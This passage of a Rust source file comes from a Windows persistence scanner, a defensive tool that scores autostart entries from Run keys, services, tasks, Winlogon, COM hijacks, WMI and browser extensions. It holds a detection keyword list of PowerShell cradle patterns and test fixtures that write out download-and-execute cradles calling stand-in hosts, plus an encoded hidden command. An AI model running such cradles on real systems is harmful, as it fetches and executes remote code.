        &format!(r"{prefix}{STARTUP_APPROVED}\{sub}"),
        KEY_WOW64_64KEY,
    ) {
        for (name, _, data) in k.values() {
            if let Some(&b) = data.first() {
                map.insert(name.to_lowercase(), b & 1 == 1);
            }
        }
    }
    map
}

fn collect_run_keys(out: &mut Vec<(AutorunCandidate, HashMap<String, String>)>) {
    let mut hives = vec![Hive {
        root: HKEY_LOCAL_MACHINE,
        prefix: String::new(),
        label: "HKLM".into(),
        env: HashMap::new(),
        profile: None,
    }];
    hives.extend(loaded_user_hives());
    for hive in &hives {
        let approved_run = approved_disabled(hive.root, &hive.prefix, "Run");
        let approved_run32 = approved_disabled(hive.root, &hive.prefix, "Run32");
        let views: &[(REG_SAM_FLAGS, &str)] =
            &[(KEY_WOW64_64KEY, ""), (KEY_WOW64_32KEY, r" (WOW64)")];
        for (sub, loc) in RUN_SUBKEYS {
            for (view, suffix) in views {
                let path = format!("{}{sub}", hive.prefix);
                let Some(key) = open_key(hive.root, &path, *view) else {
                    continue;
                };
                let approved = if suffix.is_empty() {
                    &approved_run
                } else {
                    &approved_run32
                };
                for (name, ty, data) in key.values() {
                    let Some(command) = reg_string(ty, &data) else {
                        continue;
                    };
                    if command.is_empty() {
                        continue;
                    }
                    let enabled = !approved.get(&name.to_lowercase()).copied().unwrap_or(false);
                    out.push((
                        AutorunCandidate {
                            location: *loc,
                            name: if name.is_empty() {
                                "(Default)".into()
                            } else {
                                name
                            },
                            source: format!(r"{}\{sub}{suffix}", hive.label),
                            command,
                            enabled,
                            hidden_task: false,
                            location_flag: None,
                        },
                        hive.env.clone(),
                    ));
                }
            }
        }
    }
}

type StartupFolderScan = (PathBuf, HashMap<String, bool>, HashMap<String, String>);

fn collect_startup_folders(out: &mut Vec<(AutorunCandidate, HashMap<String, String>)>) {
    let program_data = std::env::var("ProgramData").unwrap_or_else(|_| r"C:\ProgramData".into());
    let mut folders: Vec<StartupFolderScan> = vec![(
        PathBuf::from(format!(
            r"{program_data}\Microsoft\Windows\Start Menu\Programs\StartUp"
        )),
        approved_disabled(HKEY_LOCAL_MACHINE, "", "StartupFolder"),
        HashMap::new(),
    )];
    for hive in loaded_user_hives() {
        if let Some(profile) = &hive.profile {
            folders.push((
                profile.join(STARTUP_FOLDER_SUFFIX),
                approved_disabled(hive.root, &hive.prefix, "StartupFolder"),
                hive.env.clone(),
            ));
        }
    }
    // Profiles whose hive is not loaded (users logged off) are still scanned on disk.
    let drive = std::env::var("SystemDrive").unwrap_or_else(|_| "C:".into());
    if let Ok(rd) = std::fs::read_dir(format!(r"{drive}\Users")) {
        for e in rd.flatten() {
            let p = e.path().join(STARTUP_FOLDER_SUFFIX);
            if !folders.iter().any(|(f, _, _)| f.eq(&p)) {
                let env = user_env(&e.path().to_string_lossy());
                folders.push((p, HashMap::new(), env));
            }
        }
    }
    for (folder, approved, env) in folders {
        let Ok(rd) = std::fs::read_dir(&folder) else {
            continue;
        };
        for e in rd.flatten() {
            let path = e.path();
            let file_name = e.file_name().to_string_lossy().into_owned();
            if file_name.eq_ignore_ascii_case("desktop.ini") || path.is_dir() {
                continue;
            }
            let command = if file_name.to_lowercase().ends_with(".lnk") {
                match read_bounded_file(&path).as_deref().and_then(parse_lnk) {
                    Some((target, args)) if target.is_empty() && !args.is_empty() => {
                        format!("\"{}\" {args}", path.display())
                    }
                    Some((target, args)) if args.is_empty() => format!("\"{target}\""),
                    Some((target, args)) => format!("\"{target}\" {args}"),
                    None => format!("\"{}\"", path.display()),
                }
            } else {
                format!("\"{}\"", path.display())
            };
            let enabled = !approved
                .get(&file_name.to_lowercase())
                .copied()
                .unwrap_or(false);
            out.push((
                AutorunCandidate {
                    location: AutorunLocation::StartupFolder,
                    name: file_name,
                    source: folder.display().to_string(),
                    command,
                    enabled,
                    hidden_task: false,
                    location_flag: None,
                },
                env.clone(),
            ));
        }
    }
}

fn collect_services(out: &mut Vec<(AutorunCandidate, HashMap<String, String>)>) {
    let Some(services) = open_key(HKEY_LOCAL_MACHINE, SERVICES_KEY, KEY_WOW64_64KEY) else {
        return;
    };
    let root = system_root().to_lowercase();
    for name in services.subkeys() {
        let Some(svc) = open_key(services.0, &name, KEY_WOW64_64KEY) else {
            continue;
        };
        let (Some(start), Some(ty)) = (svc.query_dword("Start"), svc.query_dword("Type")) else {
            continue;
        };
        let is_driver = ty & 0x3 != 0;
        // 0 boot, 1 system, 2 automatic; for kernel drivers also include 3 (demand-start) to catch BYOVD.
        if (!is_driver && start > 2) || (is_driver && start > 3) {
            continue;
        }
        let Some(image) = svc.query_string("ImagePath") else {
            continue;
        };
        let mut command = image.clone();
        let mut location_flag = None;
        if image.to_lowercase().contains(r"\svchost.exe") {
            if let Some(dll) = open_key(svc.0, "Parameters", KEY_WOW64_64KEY)
                .and_then(|p| p.query_string("ServiceDll"))
            {
                let dll_lower = expand_env(&dll, &HashMap::new()).to_lowercase();
                if !dll_lower.starts_with(&format!(r"{root}\")) {
                    location_flag = Some((
                        50,
                        "svchost-hosted ServiceDll outside the Windows directory".to_string(),
                    ));
                }
                command = format!("\"{dll}\"");
            }
        }
        out.push((
            AutorunCandidate {
                location: if is_driver {
                    AutorunLocation::Driver
                } else {
                    AutorunLocation::Service
                },
                name,
                source: format!(r"HKLM\{SERVICES_KEY}"),
                command,
                enabled: true,
                hidden_task: false,
                location_flag,
            },
            HashMap::new(),
        ));
    }
}

fn collect_tasks(
    dir: &Path,
    rel: &str,
    out: &mut Vec<(AutorunCandidate, HashMap<String, String>)>,
    depth: u32,
) {
    if depth > 8 {
        return;
    }
    let Ok(rd) = std::fs::read_dir(dir) else {
        return;
    };
    for e in rd.flatten() {
        let path = e.path();
        let name = e.file_name().to_string_lossy().into_owned();
        let task_path = format!(r"{rel}\{name}");
        if path.is_dir() {
            collect_tasks(&path, &task_path, out, depth + 1);
            continue;
        }
        let Some(def) = read_bounded_file(&path).as_deref().and_then(parse_task_xml) else {
            continue;
        };
        for (cmd, args) in def.actions {
            let quoted = if cmd.starts_with('"') {
                cmd.clone()
            } else {
                format!("\"{cmd}\"")
            };
            let command = if args.is_empty() {
                quoted
            } else {
                format!("{quoted} {args}")
            };
            out.push((
                AutorunCandidate {
                    location: AutorunLocation::ScheduledTask,
                    name: task_path.clone(),
                    source: path.display().to_string(),
                    command,
                    enabled: def.enabled,
                    hidden_task: def.hidden,
                    location_flag: None,
                },
                HashMap::new(),
            ));
        }
    }
}

fn collect_winlogon_ifeo_appinit(out: &mut Vec<(AutorunCandidate, HashMap<String, String>)>) {
    let root = system_root();
    // Per-user Winlogon persistence (HKU\<sid>\...\Winlogon\Shell & Userinit) requires no admin rights.
    for hive in loaded_user_hives() {
        let sub = format!("{}{WINLOGON_KEY}", hive.prefix);
        if let Some(k) = open_key(hive.root, &sub, KEY_WOW64_64KEY) {
            for val_name in ["Shell", "Userinit"] {
                if let Some(cmd) = k.query_string(val_name) {
                    if !cmd.trim().is_empty() {
                        out.push((
                            AutorunCandidate {
                                location: AutorunLocation::Winlogon,
                                name: format!("{val_name} (User)"),
                                source: format!(r"{}\{WINLOGON_KEY}", hive.label),
                                command: cmd,
                                enabled: true,
                                hidden_task: false,
                                location_flag: Some((
                                    90,
                                    format!("Per-user Winlogon {val_name} hijacking entry"),
                                )),
                            },
                            hive.env.clone(),
                        ));
                    }
                }
            }
        }
    }
    if let Some(k) = open_key(HKEY_LOCAL_MACHINE, WINLOGON_KEY, KEY_WOW64_64KEY) {
        if let Some(shell) = k.query_string("Shell") {
            let norm = shell.trim().trim_end_matches(',').to_lowercase();
            let ok =
                norm == "explorer.exe" || norm == format!(r"{}\explorer.exe", root.to_lowercase());
            out.push((
                AutorunCandidate {
                    location: AutorunLocation::Winlogon,
                    name: "Shell".into(),
                    source: format!(r"HKLM\{WINLOGON_KEY}"),
                    command: shell,
                    enabled: true,
                    hidden_task: false,
                    location_flag: (!ok).then(|| {
                        (
                            90,
                            "Winlogon Shell replaced (expected explorer.exe)".to_string(),
                        )
                    }),
                },
                HashMap::new(),
            ));
        }
        if let Some(userinit) = k.query_string("Userinit") {
            let parts: Vec<String> = userinit
                .split(',')
                .map(|s| s.trim().to_lowercase())
                .filter(|s| !s.is_empty())
                .collect();
            let expected = format!(r"{}\system32\userinit.exe", root.to_lowercase());
            let ok = parts.len() == 1 && (parts[0] == expected || parts[0] == "userinit.exe");
            out.push((
                AutorunCandidate {
                    location: AutorunLocation::Winlogon,
                    name: "Userinit".into(),
                    source: format!(r"HKLM\{WINLOGON_KEY}"),
                    command: userinit,
                    enabled: true,
                    hidden_task: false,
                    location_flag: (!ok).then(|| {
                        (
                            90,
                            "Winlogon Userinit has extra programs appended (logon backdoor)"
                                .to_string(),
                        )
                    }),
                },
                HashMap::new(),
            ));
        }
    }

    if let Some(ifeo) = open_key(HKEY_LOCAL_MACHINE, IFEO_KEY, KEY_WOW64_64KEY) {
        for exe in ifeo.subkeys() {
            let Some(k) = open_key(ifeo.0, &exe, KEY_WOW64_64KEY) else {
                continue;
            };
            if let Some(dbg) = k.query_string("Debugger").filter(|d| !d.is_empty()) {
                out.push((
                    AutorunCandidate {
                        location: AutorunLocation::IfeoDebugger,
                        name: exe.clone(),
                        source: format!(r"HKLM\{IFEO_KEY}\{exe}"),
                        command: dbg,
                        enabled: true,
                        hidden_task: false,
                        location_flag: Some((
                            70,
                            format!("IFEO Debugger hijacks every launch of {exe}"),
                        )),
                    },
                    HashMap::new(),
                ));
            }
        }
    }

    if let Some(spe) = open_key(HKEY_LOCAL_MACHINE, SILENT_EXIT_KEY, KEY_WOW64_64KEY) {
        for exe in spe.subkeys() {
            let Some(k) = open_key(spe.0, &exe, KEY_WOW64_64KEY) else {
                continue;
            };
            if let Some(mon) = k.query_string("MonitorProcess").filter(|m| !m.is_empty()) {
                out.push((
                    AutorunCandidate {
                        location: AutorunLocation::SilentProcessExit,
                        name: exe.clone(),
                        source: format!(r"HKLM\{SILENT_EXIT_KEY}\{exe}"),
                        command: mon,
                        enabled: true,
                        hidden_task: false,
                        location_flag: Some((
                            70,
                            format!("SilentProcessExit monitor runs whenever {exe} exits"),
                        )),
                    },
                    HashMap::new(),
                ));
            }
        }
    }

    for (view, suffix) in [(KEY_WOW64_64KEY, ""), (KEY_WOW64_32KEY, " (WOW64)")] {
        let Some(k) = open_key(HKEY_LOCAL_MACHINE, WINDOWS_KEY, view) else {
            continue;
        };
        let dlls = k.query_string("AppInit_DLLs").unwrap_or_default();
        if dlls.trim().is_empty() {
            continue;
        }
        let load = k.query_dword("LoadAppInit_DLLs").unwrap_or(0) != 0;
        for dll in dlls.split([',', ' ']).filter(|d| !d.trim().is_empty()) {
            out.push((
                AutorunCandidate {
                    location: AutorunLocation::AppInitDlls,
                    name: dll.to_string(),
                    source: format!(r"HKLM\{WINDOWS_KEY}{suffix}"),
                    command: format!("\"{dll}\""),
                    enabled: load,
                    hidden_task: false,
                    location_flag: Some((
                        if load { 60 } else { 30 },
                        "AppInit_DLLs injects this DLL into every GUI process".to_string(),
                    )),
                },
                HashMap::new(),
            ));
        }
    }
}

/// Raise an entry to High Risk with the offline IOC hits as its leading reasons.
pub fn apply_ioc_hits(entry: &mut AutorunEntry, hits: &[String]) {
    if hits.is_empty() {
        return;
    }
    let mut reasons = hits.to_vec();
    reasons.append(&mut entry.risk_reasons);
    entry.risk_reasons = reasons;
    entry.risk_score = 100;
    entry.trust_level = TrustLevel::HighRisk;
    entry.is_microsoft = false;
}

/// [`scan_autoruns_with`] using only the built-in YARA-lite rules.
pub fn scan_autoruns() -> Vec<AutorunEntry> {
    scan_autoruns_with(&FileScanner::builtin())
}

/// Score PowerShell profile script contents for encoded/fileless cradle persistence.
pub fn assess_ps_profile_content(content: &str) -> Option<(u32, String)> {
    let lower = content.to_lowercase();
    let suspicious = [
        "-enc",
        "-encodedcommand",
        "frombase64string",
        "downloadstring",
        "invoke-expression",
        "iex(",
        "iex ",
        "-windowstyle hidden",
        "invoke-webrequest",
        "add-mppreference",
    ];
    let matched: Vec<&str> = suspicious
        .iter()
        .copied()
        .filter(|p| lower.contains(p))
        .collect();
    if matched.is_empty() {
        None
    } else {
        Some((
            70,
            format!(
                "PowerShell profile contains suspicious script patterns: {}",
                matched.join(", ")
            ),
        ))
    }
}

/// Inspect a Chromium extension `manifest.json` for sideloading or dangerous permission combos.
pub fn is_suspicious_extension_manifest(manifest_json: &str) -> Option<String> {
    let val: serde_json::Value = serde_json::from_str(manifest_json).ok()?;
    let update_url = val
        .get("update_url")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .to_lowercase();
    let is_official_store = update_url.contains("clients2.google.com/service/update2/crx")
        || update_url.contains("edge.microsoft.com/extensionwebstorebase");
    let mut perms: Vec<String> = Vec::new();
    for field in ["permissions", "host_permissions"] {
        if let Some(arr) = val.get(field).and_then(|v| v.as_array()) {
            for item in arr {
                if let Some(s) = item.as_str() {
                    perms.push(s.to_lowercase());
                }
            }
        }
    }
    let has_all_urls = perms
        .iter()
        .any(|p| p == "<all_urls>" || p == "*://*/*" || p == "http://*/*" || p == "https://*/*");
    let has_sensitive = perms
        .iter()
        .any(|p| matches!(p.as_str(), "cookies" | "webrequest" | "nativemessaging"));
    if !is_official_store {
        Some("Sideloaded/unpacked browser extension without official Web Store update_url".into())
    } else if has_all_urls && has_sensitive {
        Some("Browser extension requests <all_urls> with cookies/webRequest/nativeMessaging".into())
    } else {
        None
    }
}

fn collect_com_hijacks(out: &mut Vec<(AutorunCandidate, HashMap<String, String>)>) {
    let mut count = 0usize;
    for hive in loaded_user_hives() {
        let sub = if hive.prefix.is_empty() {
            r"Software\Classes\CLSID".to_string()
        } else {
            format!(r"{}\Software\Classes\CLSID", hive.prefix)
        };
        let Some(clsid_root) = open_key(hive.root, &sub, KEY_WOW64_64KEY) else {
            continue;
        };
        for clsid in clsid_root.subkeys() {
            if count >= 2048 {
                return;
            }
            count += 1;
            let Some(k) = open_key(clsid_root.0, &clsid, KEY_WOW64_64KEY) else {
                continue;
            };
            for server_kind in ["InprocServer32", "LocalServer32"] {
                let Some(sk) = open_key(k.0, server_kind, KEY_WOW64_64KEY) else {
                    continue;
                };
                let Some(raw) = sk.query_string("") else {
                    continue;
                };
                let expanded = expand_env(&raw, &hive.env);
                let lower = expanded.to_lowercase();
                let risky_dir = lower.contains(r"\appdata\")
                    || lower.contains(r"\temp\")
                    || lower.contains(r"\downloads\")
                    || lower.contains(r"\users\public\");
                if risky_dir {
                    out.push((
                        AutorunCandidate {
                            location: AutorunLocation::ComHijack,
                            name: format!("{clsid} ({server_kind})"),
                            source: format!(r"{}\{sub}\{clsid}", hive.label),
                            command: expanded,
                            enabled: true,
                            hidden_task: false,
                            location_flag: Some((
                                55,
                                "Per-user COM hijack pointing into a user-writable directory"
                                    .to_string(),
                            )),
                        },
                        hive.env.clone(),
                    ));
                }
            }
        }
    }
}

fn collect_powershell_profiles(out: &mut Vec<(AutorunCandidate, HashMap<String, String>)>) {
    let drive = std::env::var("SystemDrive").unwrap_or_else(|_| "C:".into());
    let Ok(rd) = std::fs::read_dir(format!(r"{drive}\Users")) else {
        return;
    };
    for e in rd.flatten() {
        let profile_dir = e.path();
        if !profile_dir.is_dir() {
            continue;
        }
        for rel in [
            r"Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1",
            r"Documents\PowerShell\Microsoft.PowerShell_profile.ps1",
        ] {
            let p = profile_dir.join(rel);
            if !p.is_file() {
                continue;
            }
            let Ok(bytes) = std::fs::read(&p) else {
                continue;
            };
            if bytes.is_empty() || bytes.len() > 256 * 1024 {
                continue;
            }
            let content = String::from_utf8_lossy(&bytes);
            if content.trim().is_empty() {
                continue;
            }
            let flag = assess_ps_profile_content(&content);
            out.push((
                AutorunCandidate {
                    location: AutorunLocation::PowerShellProfile,
                    name: p
                        .file_name()
                        .map(|n| n.to_string_lossy().into_owned())
                        .unwrap_or_else(|| "profile.ps1".into()),
                    source: p.display().to_string(),
                    command: format!("\"{}\"", p.display()),
                    enabled: true,
                    hidden_task: false,
                    location_flag: flag,
                },
                user_env(&profile_dir.to_string_lossy()),
            ));
        }
    }
}

fn collect_browser_extensions(out: &mut Vec<(AutorunCandidate, HashMap<String, String>)>) {
    let drive = std::env::var("SystemDrive").unwrap_or_else(|_| "C:".into());
    let Ok(rd) = std::fs::read_dir(format!(r"{drive}\Users")) else {
        return;
    };
    let browser_dirs = [
        (
            "Chrome",
            r"AppData\Local\Google\Chrome\User Data\Default\Extensions",
        ),
        (
            "Edge",
            r"AppData\Local\Microsoft\Edge\User Data\Default\Extensions",
        ),
        (
            "Brave",
            r"AppData\Local\BraveSoftware\Brave-Browser\User Data\Default\Extensions",
        ),
    ];
    for user in rd.flatten() {
        let profile = user.path();
        for (browser, suffix) in browser_dirs {
            let ext_root = profile.join(suffix);
            let Ok(ext_ids) = std::fs::read_dir(&ext_root) else {
                continue;
            };
            for ext_id in ext_ids.flatten().take(128) {
                let Ok(versions) = std::fs::read_dir(ext_id.path()) else {
                    continue;
                };
                if let Some(ver) = versions.flatten().next() {
                    let manifest_path = ver.path().join("manifest.json");
                    if let Ok(meta) = std::fs::metadata(&manifest_path) {
                        if meta.len() > 64 * 1024 {
                            continue;
                        }
                    } else {
                        continue;
                    }
                    let Ok(text) = std::fs::read_to_string(&manifest_path) else {
                        continue;
                    };
                    if let Some(reason) = is_suspicious_extension_manifest(&text) {
                        let ext_name = serde_json::from_str::<serde_json::Value>(&text)
                            .ok()
                            .and_then(|v| {
                                v.get("name").and_then(|n| n.as_str()).map(str::to_string)
                            })
                            .unwrap_or_else(|| ext_id.file_name().to_string_lossy().into_owned());
                        out.push((
                            AutorunCandidate {
                                location: AutorunLocation::BrowserExtension,
                                name: format!("{browser}: {ext_name}"),
                                source: ext_root.display().to_string(),
                                command: format!("\"{}\"", manifest_path.display()),
                                enabled: true,
                                hidden_task: false,
                                location_flag: Some((45, reason)),
                            },
                            user_env(&profile.to_string_lossy()),
                        ));
                    }
                }
            }
        }
    }
}

fn collect_wmi_subscriptions(out: &mut Vec<(AutorunCandidate, HashMap<String, String>)>) {
    use std::os::windows::process::CommandExt;
    const CREATE_NO_WINDOW: u32 = 0x0800_0000;
    let Ok(ps_exe) = crate::managed::system32_exe(r"WindowsPowerShell\v1.0\powershell.exe") else {
        return;
    };
    let Ok(output) = std::process::Command::new(ps_exe)
        .args([
            "-NoProfile",
            "-NonInteractive",
            "-WindowStyle",
            "Hidden",
            "-Command",
            "Get-CimInstance -Namespace root\\subscription -ClassName __EventConsumer -ErrorAction SilentlyContinue | Where-Object { $_.Name -ne 'SCM Event Log Consumer' } | Select-Object Name,CommandLineTemplate,ExecutablePath | ConvertTo-Json -Compress",
        ])
        .creation_flags(CREATE_NO_WINDOW)
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null())
        .output()
    else {
        return;
    };
    if !output.status.success() || output.stdout.is_empty() {
        return;
    }
    let text = String::from_utf8_lossy(&output.stdout);
    let trimmed = text.trim();
    if trimmed.is_empty() {
        return;
    }
    let Ok(val) = serde_json::from_str::<serde_json::Value>(trimmed) else {
        return;
    };
    let items: Vec<&serde_json::Value> = match &val {
        serde_json::Value::Array(arr) => arr.iter().collect(),
        obj @ serde_json::Value::Object(_) => vec![obj],
        _ => Vec::new(),
    };
    for item in items.into_iter().take(32) {
        let name = item
            .get("Name")
            .and_then(|v| v.as_str())
            .unwrap_or("WMI Consumer")
            .to_string();
        let cmd = item
            .get("CommandLineTemplate")
            .and_then(|v| v.as_str())
            .or_else(|| item.get("ExecutablePath").and_then(|v| v.as_str()))
            .unwrap_or("")
            .to_string();
        out.push((
            AutorunCandidate {
                location: AutorunLocation::WmiSubscription,
                name,
                source: r"ROOT\subscription\__EventConsumer".into(),
                command: cmd,
                enabled: true,
                hidden_task: false,
                location_flag: Some((
                    85,
                    "WMI Event Subscription persistence consumer detected".to_string(),
                )),
            },
            HashMap::new(),
        ));
    }
}

/// Enumerate and score every autostart entry, checking each existing image against the
/// offline file IOCs of `scanner`. Blocking (signature checks, file reads): run on a worker.
///
/// Results are sorted by descending risk, then location and name.
pub fn scan_autoruns_with(scanner: &FileScanner) -> Vec<AutorunEntry> {
    let mut cands = Vec::new();
    collect_run_keys(&mut cands);
    collect_startup_folders(&mut cands);
    collect_services(&mut cands);
    collect_tasks(
        &PathBuf::from(format!(r"{}\System32\Tasks", system_root())),
        "",
        &mut cands,
        0,
    );
    collect_winlogon_ifeo_appinit(&mut cands);
    collect_com_hijacks(&mut cands);
    collect_powershell_profiles(&mut cands);
    collect_browser_extensions(&mut cands);
    collect_wmi_subscriptions(&mut cands);

    let mut sig_cache: HashMap<String, SignatureStatus> = HashMap::new();
    let mut entries: Vec<AutorunEntry> = cands
        .into_iter()
        .map(|(mut cand, env)| {
            cand.command = expand_env(&cand.command, &env);
            let image = resolve_image(&cand.command);
            let exists = image.as_deref().is_some_and(|p| Path::new(p).is_file());
            let sig = match image.as_deref() {
                Some(p) if exists => sig_cache
                    .entry(p.to_lowercase())
                    .or_insert_with(|| verify_file_signature(Path::new(p)))
                    .clone(),
                _ => SignatureStatus::Unsigned,
            };
            let mut entry = assess_autorun(&cand, image.as_deref(), exists, &sig);
            if let Some(p) = image.as_deref().filter(|_| exists) {
                if cand.location == AutorunLocation::Driver {
                    if let Some(sha) = crate::forensics::compute_file_sha256(Path::new(p)) {
                        if let Some(drv_name) = lookup_loldriver_sha256(&sha) {
                            apply_ioc_hits(
                                &mut entry,
                                &[format!(
                                    "Known vulnerable BYOVD driver (LOLDrivers: {drv_name})"
                                )],
                            );
                        }
                    }
                }
                apply_ioc_hits(&mut entry, scanner.scan_blocking(p, &sig).reasons());
            }
            entry
        })
        .collect();

    entries.sort_by(|a, b| {
        b.risk_score
            .cmp(&a.risk_score)
            .then_with(|| a.location.badge_label().cmp(b.location.badge_label()))
            .then_with(|| a.name.to_lowercase().cmp(&b.name.to_lowercase()))
    });
    entries
}

/// `true` when `entry` deserves a security finding (High Risk and actually enabled).
pub use tete_core::types::is_alert_worthy;

#[cfg(test)]
mod tests {
    use super::*;

    fn cand(location: AutorunLocation, command: &str) -> AutorunCandidate {
        AutorunCandidate {
            location,
            name: "x".into(),
            source: "test".into(),
            command: command.into(),
            enabled: true,
            hidden_task: false,
            location_flag: None,
        }
    }

    #[test]
    fn command_splitting_and_resolution() {
        let (img, args) = split_command(r#""C:\Program Files\App\app.exe" --tray"#);
        assert_eq!(img, r"C:\Program Files\App\app.exe");
        assert_eq!(args, "--tray");

        let (img, _) = split_command(r"\SystemRoot\System32\drivers\acpi.sys");
        assert!(img.to_lowercase().ends_with(r"\system32\drivers\acpi.sys"));
        assert!(!img.starts_with('\\'));

        let (img, args) =
            split_command(r"C:\Windows\system32\rundll32.exe C:\Users\A\AppData\x.dll,Start");
        assert!(img.to_lowercase().ends_with("rundll32.exe"));
        assert_eq!(args, r"C:\Users\A\AppData\x.dll,Start");
        assert_eq!(
            resolve_image(r"C:\Windows\system32\rundll32.exe C:\Users\A\AppData\x.dll,Start")
                .as_deref(),
            Some(r"C:\Users\A\AppData\x.dll")
        );
        assert_eq!(
            resolve_image(r#"wscript.exe //B "C:\Users\A\AppData\Roaming\upd.vbs""#).as_deref(),
            Some(r"C:\Users\A\AppData\Roaming\upd.vbs")
        );
        let resolved = resolve_image("explorer.exe").expect("bare name");
        assert!(resolved.to_lowercase().ends_with(r"\explorer.exe"));
        assert!(Path::new(&resolved).exists());

        let mut env = HashMap::new();
        env.insert("APPDATA".into(), r"C:\Users\Bob\AppData\Roaming".into());
        assert_eq!(
            expand_env(r"%AppData%\x\y.exe %NOPE_VAR_XYZ% 50%", &env),
            r"C:\Users\Bob\AppData\Roaming\x\y.exe %NOPE_VAR_XYZ% 50%"
        );
    }

    #[test]
    fn task_xml_parsing() {
        let xml = r#"<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2"><Settings><Enabled>true</Enabled><Hidden>true</Hidden></Settings>
<Actions Context="Author"><Exec><Command>powershell.exe</Command>
<Arguments>-w hidden -c &quot;iex (New-Object Net.WebClient).DownloadString('http://x.y/a')&quot;</Arguments></Exec>
<Exec><Command>C:\Tools\b.exe</Command></Exec></Actions></Task>"#;
        let mut bytes = vec![0xFF, 0xFE];
        for u in xml.encode_utf16() {
            bytes.extend_from_slice(&u.to_le_bytes());
        }
        let def = parse_task_xml(&bytes).expect("parsed");
        assert!(def.enabled && def.hidden);
        assert_eq!(def.actions.len(), 2);
        assert!(def.actions[0].1.contains("\"iex"));
        assert_eq!(
            def.actions[1],
            (r"C:\Tools\b.exe".to_string(), String::new())
        );
        assert!(parse_task_xml(b"not xml").is_none());
    }

    #[test]
    fn lnk_parsing_local_base_path_and_arguments() {
        // Minimal Shell Link: header + LinkInfo(LocalBasePath) + ARGUMENTS (unicode).
        let target = b"C:\\Users\\A\\AppData\\Roaming\\evil.exe\0";
        let mut b = vec![0u8; 0x4C];
        b[0] = 0x4C;
        let flags: u32 = 0x2 | 0x20 | 0x80;
        b[0x14..0x18].copy_from_slice(&flags.to_le_bytes());
        let header = 0x1Cu32;
        let info_size = header + target.len() as u32;
        b.extend_from_slice(&info_size.to_le_bytes());
        b.extend_from_slice(&header.to_le_bytes());
        b.extend_from_slice(&1u32.to_le_bytes()); // VolumeIDAndLocalBasePath
        b.extend_from_slice(&0u32.to_le_bytes()); // VolumeIDOffset
        b.extend_from_slice(&header.to_le_bytes()); // LocalBasePathOffset
        b.extend_from_slice(&0u32.to_le_bytes()); // CommonNetworkRelativeLinkOffset
        b.extend_from_slice(&0u32.to_le_bytes()); // CommonPathSuffixOffset
        b.extend_from_slice(target);
        let args: Vec<u16> = "--silent".encode_utf16().collect();
        b.extend_from_slice(&(args.len() as u16).to_le_bytes());
        for u in &args {
            b.extend_from_slice(&u.to_le_bytes());
        }
        let (t, a) = parse_lnk(&b).expect("lnk");
        assert_eq!(t, r"C:\Users\A\AppData\Roaming\evil.exe");
        assert_eq!(a, "--silent");
        assert!(parse_lnk(b"garbage").is_none());
    }

    #[test]
    fn risk_scoring_of_persistence_entries() {
        let ms = SignatureStatus::Signed {
            publisher: "Microsoft Windows".into(),
            is_microsoft: true,
            thumbprint: None,
        };
        let clean = assess_autorun(
            &cand(
                AutorunLocation::Service,
                r"C:\Windows\System32\svchost.exe -k netsvcs",
            ),
            Some(r"C:\Windows\System32\svchost.exe"),
            true,
            &ms,
        );
        assert_eq!(clean.trust_level, TrustLevel::SystemTrusted);
        assert!(clean.is_microsoft);
        assert!(!is_alert_worthy(&clean));

        let cradle = assess_autorun(
            &cand(
                AutorunLocation::RunKey,
                r#"powershell.exe -w hidden -enc SQBFAFgA"#,
            ),
            Some(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
            true,
            &ms,
        );
        assert_eq!(cradle.trust_level, TrustLevel::HighRisk);
        assert!(is_alert_worthy(&cradle));

        let dropper = assess_autorun(
            &cand(
                AutorunLocation::RunKey,
                r#""C:\Users\A\AppData\Roaming\svch0st.exe""#,
            ),
            Some(r"C:\Users\A\AppData\Roaming\svch0st.exe"),
            true,
            &SignatureStatus::Unsigned,
        );
        assert_eq!(dropper.trust_level, TrustLevel::HighRisk);
        assert!(dropper.risk_reasons.iter().any(|r| r.contains("imitates")));

        let mut shell = cand(
            AutorunLocation::Winlogon,
            r"explorer.exe, C:\ProgramData\x.exe",
        );
        shell.location_flag = Some((90, "Winlogon Shell replaced".into()));
        let hijack = assess_autorun(&shell, Some(r"C:\Windows\explorer.exe"), true, &ms);
        assert_eq!(hijack.trust_level, TrustLevel::HighRisk);
        assert!(!hijack.is_microsoft);

        let orphan = assess_autorun(
            &cand(AutorunLocation::ScheduledTask, r#""C:\Gone\old.exe""#),
            Some(r"C:\Gone\old.exe"),
            false,
            &SignatureStatus::Unsigned,
        );
        assert_eq!(orphan.trust_level, TrustLevel::Suspicious);

        let mut disabled = cradle.clone();
        disabled.enabled = false;
        assert!(!is_alert_worthy(&disabled));
    }

    #[test]
    fn live_scan_enumerates_core_autostart_locations() {
        let entries = scan_autoruns();
        assert!(
            entries.iter().any(|e| matches!(
                e.location,
                AutorunLocation::Service | AutorunLocation::Driver
            )),
            "auto-start services/drivers must be listed"
        );
        assert!(entries
            .iter()
            .any(|e| e.location == AutorunLocation::Winlogon && e.name == "Userinit"));
        assert!(entries
            .windows(2)
            .all(|w| w[0].risk_score >= w[1].risk_score));
    }

    #[test]
    fn phase2_loldrivers_ps_profile_and_extension_checks() {
        assert!(lookup_loldriver_sha256(
            "01aa278b07b58dc46c84bd0b1b5c8e9ee4e62ea0bf7a695862444af32e87f1fd"
        )
        .is_some());
        assert!(lookup_loldriver_sha256("0000").is_none());

        assert!(assess_ps_profile_content(
            "iex (New-Object Net.WebClient).DownloadString('https://evil')"
        )
        .is_some());
        assert!(assess_ps_profile_content("Set-Alias ll Get-ChildItem").is_none());

        let sideloaded = r#"{"name":"TestExt","permissions":["tabs"]}"#;
        assert!(is_suspicious_extension_manifest(sideloaded).is_some());
        let risky_store = r#"{"name":"Spy","update_url":"https://clients2.google.com/service/update2/crx","host_permissions":["<all_urls>"],"permissions":["cookies"]}"#;
        assert!(is_suspicious_extension_manifest(risky_store).is_some());
        let clean_store = r#"{"name":"Clean","update_url":"https://clients2.google.com/service/update2/crx","permissions":["storage"]}"#;
        assert!(is_suspicious_extension_manifest(clean_store).is_none());
    }
}
